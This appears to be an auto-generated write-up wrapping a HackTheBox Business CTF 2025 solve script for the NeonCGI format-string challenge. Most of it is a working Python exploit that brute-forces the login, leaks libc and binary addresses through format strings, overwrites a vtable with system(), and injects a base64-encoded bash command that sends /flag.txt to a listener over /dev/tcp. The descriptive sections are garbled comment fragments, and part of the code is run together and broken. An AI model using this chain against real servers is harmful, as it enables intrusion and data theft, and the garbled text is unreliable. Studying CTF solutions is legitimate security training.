# htb

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-89B358045A0ADA50`
> Repository: hackthebox/business-ctf-2025
> Original path: pwn/NeonCGI/htb/solve.py
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/pwn/NeonCGI/htb/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

!/usr/bin/env python3 starting a socket for a connect back parameters that needs to be set

## Concept

!/usr/bin/env python3 starting a socket for a connect back parameters that needs to be set

## Objective

Use the documented htb script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- htb
- binary_exploitation
- Python

## Tools

python, pwntools, checksec

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 starting a socket for a connect back parameters that needs to be set

**Expected:** The script's inputs and assumptions match the target.

### exploitation: htb

Run the documented htb script with challenge-specific values.

```python
#!/usr/bin/env python3

import requests
from pwn import *
from urllib.parse import quote

if args.HOST and not args.LISTEN:
    log.warn("If running against the real challenge, run with `LISTEN=your.public.ip.address`")

LOGS_MAX    = 0x8000 - 2
CRLF        = b'\r\n'

e,libc      = ELF('neon', checksec=False) , ELF('libc/libc.so.6', checksec=False)
session_id  = None

# starting a socket for a connect back
sock        = listen()

# parameters that needs to be set
HOST            = args.HOST or "localhost"
PORT            = args.PORT or "1337"
LISTEN          = args.LISTEN or "{target_ip}"
URL             = f'http://{HOST}:{PORT}'

CONNECT_BACK    = f'{LISTEN}:{sock.lport}'

RHOST,RPORT     = URL.split('//')[1].split(':')
LHOST,LPORT     = CONNECT_BACK.split(':')

def login(p:str):
    r = requests.post(
        f'{URL}/login',
        data={'password': p}
    )
    if r.cookies.get('session_id',None):
        return r.cookies['session_id']
    else:
        return None

def submit(message:bytes):
    requests.post(
        url     = f'{URL}/submit',
        cookies = {'session_id' : session_id},
        data    = {'message'    : message}
    )
    return

def overflow(vtable_overwrite:bytes , l:pwnlib.log.Progress = None):
    logs_offset = 0
    while logs_offset  bytes:
    return b''.join([b'%' + hex(i)[2:].zfill(2).encode() for i in data])

# bypass auth - password doesn't change between failed attempts . only binary restarts
if not session_id: 
    with log.progress('Bypassing Auth....\t\t',level=logging.CRITICAL) as l:
        for i in string.printable:
            l.status(i)
            session_id = login(i)
            if session_id:
                l.success(f'Session Acquired -> {session_id}')
                break
        else:
            l.failure('Failed to acquire session id')
            exit(1)
            
idx = 0
with log.progress('Bruteforcing....\t\t',level=logging.CRITICAL) as l:
    while True:
        l.status(f'<REDACTED_FLAG>/<REDACTED_FLAG>')
        # Overflow
        overflow(p16(e.plt['FCGI_printf']&0xffff),l)

        # Leaks# Leaks - we need some percision here
        req  = b''
        req += b'GET /login:' + url_encode(b'%c'*20 + b'%p,'*20) + b' HTTP/1.1' + CRLF
        req += b'Host: %s:%s'%(RHOST.encode(),RPORT.encode()) + CRLF
        req += b'Cookie: session_id=' + (b'%0d'*8+b'%0a'*8)*2 + CRLF
        req += CRLF

        # l.status('Wishing for leaks...')
        with context.local(log_level = 'CRITICAL'):
            r = remote(RHOST,RPORT)
            r.send(req)

            # here comes the leaks
            r.recvuntil(b'\r\n\r\n') # skip the headers
            leaks       = r.recvall(timeout=1)
            r.close()

        # check if we crached the binary already
        if b'500 Internal Server Error' in leaks:
            continue

        libc_leak   = int(leaks.split(b',')[2],base=16) - 0x2a1ca
        bin_leak    = int(leaks.split(b',')[6],base=16) - 0x2510

        l.status(f"Libc base: {hex(libc_leak)}")

        e.address       = bin_leak
        libc.address    = libc_leak

        # Exploitation . overflow then write system into the vtable
        l.status('Writing System to vtable...')
        sleep(0.5)
        overflow(p64(libc.sym.system)[:6],l)

        command = b64e(f'cat /flag.txt > /dev/tcp/{LHOST}/{LPORT}'.encode())

        r = requests.post(
            url     = f'{URL}/login'+quote(f";echo {command}|base64 -d|bash"),
            cookies = {'session_id' : session_id},
        )

        l.status('Waiting for flag...')
        _ = sock.wait_for_connection()
        x = sock.recvall()

        l.success(x.decode().strip())

        r.close() ; sock.close()
        break
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `pwn/NeonCGI/htb/solve.py`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/pwn/NeonCGI/htb/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
